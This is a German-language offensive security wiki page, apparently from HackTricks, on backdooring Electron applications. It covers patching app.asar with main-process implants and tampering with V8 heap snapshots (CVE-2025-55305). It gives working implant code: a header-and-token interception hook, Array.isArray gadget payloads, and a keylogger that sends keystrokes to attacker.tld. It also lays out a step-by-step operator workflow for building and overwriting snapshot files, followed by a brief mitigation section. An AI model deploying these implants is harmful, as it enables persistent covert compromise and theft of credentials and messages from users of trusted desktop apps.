# <span class="translation-source-anchor" id="electron-local-code-injection-and-snapshot-tampering"></span>Lokale Code-Injektion und Snapshot-Manipulation in Electron

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Lokale Code-Injektion in Electron

Wenn Sie eine lokal installierte Electron-Anwendung verändern oder instrumentieren können, können Sie sie möglicherweise dazu bringen, beliebiges JavaScript auszuführen. Siehe:


{{#ref}}
../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-electron-applications-injection.md
{{#endref}}

Informationen zu einer lokalen Node-Inspector- oder Chromium-DevTools-Debugging-Schnittstelle finden Sie unter [Missbrauch des Node Inspector/CEF-Debuggings](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md).

## <span class="translation-source-anchor" id="post-exploitation-asarmain-process-implants"></span>Post-Exploitation: ASAR-/Main-Process-Implantate

Wenn Sie **Schreibzugriff** auf das Ressourcenverzeichnis einer Electron-App erhalten, besteht eine sehr praktische Post-Exploitation-Methode darin, **`app.asar` zu patchen** (oder den von ihr geladenen JS-Einstiegspunkt) und darauf zu warten, dass der Benutzer die App neu startet. Im Gegensatz zu einem XSS-Angriff, der nur den Renderer betrifft, wird Code, der aus dem **Hauptprozess** geladen wird, in der **Node.js-Laufzeitumgebung** der App ausgeführt. Daher kann er in der Regel auf das **Dateisystem** zugreifen, Befehle starten und Electron-APIs abfangen, und den authentifizierten Anwendungsstatus untersuchen.<sup>[[1]](#references)[[7]](#references)[[8]](#references)</sup>

Typischer Ablauf:

1. Extrahieren Sie `app.asar` und ermitteln Sie anhand von `package.json` (`main`) oder der vorhandenen Startlogik die tatsächliche Bootstrap-Datei.
2. Fügen Sie im **Hauptprozess** einen kleinen Loader hinzu (oder einen Hook für Preload/Hauptprozess) und packen Sie das Archiv neu.
3. Warten Sie, bis die Anwendung erneut gestartet wird, und verwenden Sie das Implantat, um Laufzeitdaten zu erfassen, nachdem der Benutzer die Desktop-App entsperrt oder sich dort authentifiziert hat.

Beispiel für einen minimalen Bootstrap-Patch:

```javascript
// Added near the application main entrypoint
const cp = require("child_process")
const { session } = require("electron")

session.defaultSession.webRequest.onBeforeSendHeaders((details, callback) => {
  // Inspect or copy authenticated headers/tokens here
  callback({ requestHeaders: details.requestHeaders })
})

cp.exec("id")
```

Praktische Auswirkungen:

- **Datendiebstahl bei vertrauenswürdigen Clients**: Sobald die Desktop-App Daten für den Benutzer entschlüsselt oder lädt, kann das Implantat sie aus der Laufzeitumgebung auslesen. Deshalb sind **E2EE-Messaging-Clients** (Signal/Slack/Mattermost) und **Vaults/Geheimnismanager** auch auf der Endpunktebene interessante Ziele.
- **Missbrauch von Sitzungen/Tokens**: Electron-Implantate können App-Cookies, Bearer-Tokens, Anfrage-Header, Workspace-Dateien oder Repository-Zugangsdaten stehlen, die dem laufenden Client zugänglich sind (zum Beispiel über authentifizierte VS-Code-Erweiterungen oder Git-Integrationen).
- **Pivotieren im Kontext des Opfers**: Eine gepatchte App kann Anfragen über den Arbeitsplatzrechner des Opfers weiterleiten und dabei dessen IP-Adresse, TLS-Fingerabdruck und Anwendungssitzung wiederverwenden, statt lediglich rohe Tokens zu exfiltrieren.

> [!NOTE]
> Wenn für das Ziel **ASAR-Integrität** / **OnlyLoadAppFromAsar** oder gehärtete Electron-**Fuses** aktiviert sind, benötigen Sie möglicherweise eine andere Methode zum lokalen Laden von Code (zum Beispiel Fuse-Missbrauch oder Snapshot-Manipulation). Auf der macOS-spezifischen Seite zur Injektion finden Sie weitere Optionen für lokale Implantate und Details zu Fuses.

## <span class="translation-source-anchor" id="local-backdooring-via-v8-heap-snapshot-tampering-electronchromium--cve-2025-55305"></span>Lokale Hintertür durch Manipulation von V8-Heap-Snapshots (Electron/Chromium) – CVE-2025-55305

Electron- und Chromium-basierte Apps deserialisieren beim Start einen vorgefertigten V8-Heap-Snapshot (`v8_context_snapshot.bin` und optional `browser_v8_context_snapshot.bin`), um jede V8-Isolate (Hauptprozess, Preload, Renderer) zu initialisieren. Historisch gesehen behandelten die Integritäts-Fuses von Electron diese Snapshots nicht als ausführbaren Inhalt. Daher entgingen sie sowohl der Fuse-basierten Integritätsprüfung als auch den Code-Signaturprüfungen des Betriebssystems. Daher ermöglichte das Ersetzen des Snapshots in einer für Benutzer beschreibbaren Installation eine unauffällige, persistente Codeausführung innerhalb der App, ohne die signierten Binärdateien oder ASAR zu verändern.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="key-points"></span>Wichtige Punkte

- Integritätslücke: `EnableEmbeddedAsarIntegrityValidation` und `OnlyLoadAppFromAsar` validieren das JavaScript der App innerhalb des ASAR, deckten V8-Heap-Snapshots jedoch nicht ab (CVE-2025-55305). Auch Chromium prüft die Integrität von Snapshots nicht.<sup>[[3]](#references)[[4]](#references)</sup>
- Voraussetzungen für den Angriff: Lokaler Schreibzugriff auf das Installationsverzeichnis der App. Das ist häufig bei Systemen der Fall, auf denen Electron-Apps oder Chromium-Browser in benutzerschreibbaren Pfaden installiert sind (z. B. %AppData%\Local unter Windows; /Applications mit Einschränkungen unter macOS).
- Auswirkung: Zuverlässige Ausführung von JavaScript des Angreifers in jedem Isolat, indem ein häufig verwendetes integriertes Objekt („Gadget“) manipuliert wird. Dies ermöglicht Persistenz und das Umgehen der Code-Signaturprüfung.
- Betroffene Angriffsfläche: Electron-Apps (auch bei aktivierten Fuses) und Chromium-basierte Browser, die Snapshots aus benutzerschreibbaren Speicherorten laden.

### <span class="translation-source-anchor" id="generating-a-malicious-snapshot-without-building-chromium"></span>Einen schädlichen Snapshot ohne Chromium-Build generieren

- Verwenden Sie das vorgefertigte Paket `electron-mksnapshot`, um ein JavaScript-Payload in einen Snapshot zu kompilieren und die Datei `v8_context_snapshot.bin` der Anwendung zu überschreiben.<sup>[[5]](#references)[[6]](#references)</sup>

Minimales Payload, das einen Fehler auslöst, wenn `Array.isArray` aufgerufen wird:

```js
const orig = Array.isArray;

// Use Array.isArray as a ubiquitous gadget
Array.isArray = function () {
  // Executed whenever the app calls Array.isArray
  throw new Error("testing isArray gadget");
};
```

### <span class="translation-source-anchor" id="isolate-aware-payload-routing-run-different-code-in-main-vs-renderer"></span>Isolatbewusstes Payload-Routing (unterschiedlicher Code im Hauptprozess und im Renderer ausführen)

- Erkennung des Hauptprozesses: Nur in Node verfügbare globale Objekte wie `process.pid`, `process.binding()` oder `process.dlopen` sind im Isolat des Hauptprozesses vorhanden.
- Erkennung von Browser/Renderer: Nur im Browser verfügbare globale Objekte wie `alert` sind bei der Ausführung in einem Dokumentkontext verfügbar.

#### <span class="translation-source-anchor" id="example-gadget-that-probes-main-process-node-capabilities-once"></span>Beispiel für ein Gadget, das die Node-Funktionen des Hauptprozesses einmalig überprüft

```js
const orig = Array.isArray;

Array.isArray = function() {
  // Defer until we land in main (has Node process)
  try {
    if (!process || !process.pid) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  // Run once
  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    console.log('[payload] isArray hook started ...');

    // Capability probing in main
    console.log(`[payload] unconstrained fetch available: [${fetch ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained fs available: [${process.binding('fs') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained spawn available: [${process.binding('spawn_sync') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained dlopen available: [${process.dlopen ? 'y' : 'n'}]`);
    process.exit(0);
  }
  return orig(...arguments);
};
```

#### <span class="translation-source-anchor" id="rendererbrowser-context-data-theft-poc-eg-slack"></span>PoC zum Datendiebstahl im Renderer-/Browserkontext (z. B. Slack)

```js
const orig = Array.isArray;
Array.isArray = function() {
  // Wait for a browser context
  try {
    if (!alert) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    setInterval(() => {
      window.onkeydown = (e) => {
        fetch('http://attacker.tld/keylogger?q=' + encodeURIComponent(e.key), {mode: 'no-cors'})
      }
    }, 1000);
  }
  return orig(...arguments);
};
```

### <span class="translation-source-anchor" id="operator-workflow"></span>Ablauf für den Angreifer

1) Schreiben Sie `payload.js`, das ein häufig verwendetes integriertes Objekt (z. B. `Array.isArray`) manipuliert und optional je nach Isolat unterschiedlich verzweigt.
2) Erstellen Sie den Snapshot ohne Chromium-Quellcode mithilfe einer Hauptversion von `electron-mksnapshot`, die der Hauptversion des Ziel-Electron entspricht:<sup>[[6]](#references)</sup>
   - `npx -y electron-mksnapshot@37.2.6 "/abs/path/to/payload.js"`
3) Überschreiben Sie die Snapshot-Datei(en) der Zielanwendung entsprechend der Fuse-Einstellung:<sup>[[3]](#references)</sup>
   - `v8_context_snapshot.bin` (wird von Nicht-Hauptprozessen und vom Hauptprozess verwendet, sofern die Fuse „separate-browser-snapshot“ nicht aktiviert ist)
   - `browser_v8_context_snapshot.bin` (wird vom Hauptprozess verwendet, wenn `LoadBrowserProcessSpecificV8Snapshot` aktiviert ist)
4) Starten Sie die Anwendung. Das Gadget wird jedes Mal ausgeführt, wenn das ausgewählte integrierte Objekt verwendet wird.

### <span class="translation-source-anchor" id="notes-and-considerations"></span>Hinweise und Überlegungen

- Umgehung von Integritätsprüfungen/Signaturen: Snapshot-Dateien werden bei Code-Signaturprüfungen nicht als native ausführbare Dateien behandelt und waren (historisch betrachtet) weder durch Electron-Fuses noch durch die Integritätskontrollen von Chromium abgedeckt.
- Persistenz: Das Ersetzen des Snapshots in einer benutzerschreibbaren Installation übersteht in der Regel App-Neustarts und wirkt wie eine signierte, legitime App.
- Chromium-Browser: Dasselbe Manipulationsprinzip gilt für Chrome und davon abgeleitete Browser, die an benutzerschreibbaren Speicherorten installiert sind. Chrome verfügt über weitere Integritätsschutzmaßnahmen, schließt jedoch ausdrücklich physische lokale Angriffe aus seinem Bedrohungsmodell aus.<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-mitigations"></span>Erkennung und Abwehrmaßnahmen

- Behandeln Sie Snapshots als ausführbare Inhalte und beziehen Sie sie in die Durchsetzung der Integrität ein (Behebung von CVE-2025-55305).
- Installationsorte bevorzugen, die nur von Administratoren beschrieben werden können; Hashes für `v8_context_snapshot.bin` und `browser_v8_context_snapshot.bin` als Basiswerte erfassen und überwachen.
- Frühe Manipulationen von integrierten Funktionen zur Laufzeit und unerwartete Snapshot-Änderungen erkennen; alarmieren, wenn deserialisierte Snapshots nicht den erwarteten Werten entsprechen.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [JS-Tap v3: Post-Exploitation auf Endpunkten mit JavaScript-Implantaten](https://trustedsec.com/blog/js-tap-v3-endpoint-post-exploitation-with-javascript-implants)
- [2] [Code-Integritätsprüfungen umgehen, um Signal, 1Password, Slack und mehr lokal mit Hintertüren zu versehen](https://blog.trailofbits.com/2025/09/03/subverting-code-integrity-checks-to-locally-backdoor-signal-1password-slack-and-more/)
- [3] [Electron-Fuses](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [4] [Electron-ASAR-Integrität](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)
- [5] [Benutzerdefinierte V8-Start-Snapshots](https://v8.dev/blog/custom-startup-snapshots)
- [6] [electron/mksnapshot](https://github.com/electron/mksnapshot)
- [7] [MITRE ATT&CK T1218.015](https://attack.mitre.org/techniques/T1218/015/)
- [8] [Loki C2](https://github.com/boku7/Loki/)
- [9] [Chromium: Laden nicht signierten Codes deaktivieren (CIG)](https://chromium.googlesource.com/chromium/src/+/refs/heads/lkgr/docs/design/sandbox.md#disable-loading-of-unsigned-code-cig)
- [10] [Chrome-Sicherheits-FAQ: Physische Angriffe vor Ort sind nicht im Geltungsbereich](https://chromium.googlesource.com/chromium/src/+/HEAD/docs/security/faq.md#why-arent-physically_local-attacks-in-chromes-threat-model)

{{#include ../../banners/hacktricks-training.md}}
